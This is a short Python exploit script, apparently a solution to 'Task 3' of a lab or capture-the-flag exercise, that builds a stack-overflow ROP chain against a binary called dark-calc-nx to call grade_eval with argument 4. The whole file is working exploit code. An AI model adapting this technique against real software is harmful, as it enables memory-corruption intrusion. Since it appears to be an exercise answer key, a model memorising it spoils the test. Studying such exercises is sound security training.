#!/usr/bin/env python3
"""Task 3: ROP on dark-calc-nx -> grade_eval(4)."""
import sys, struct

p64 = lambda x: struct.pack('<Q', x)

payload  = b'A' * 0x18      # expression(16) + saved rbp(8)
payload += p64(0x401a33)    # pop rdi ; ret   (misaligned gadget in __libc_csu_init)
payload += p64(0x4)         # rdi = 4
payload += p64(0x401a34)    # ret             (align rsp to 16 before grade_eval)
payload += p64(0x401978)    # grade_eval

sys.stdout.buffer.write(payload)
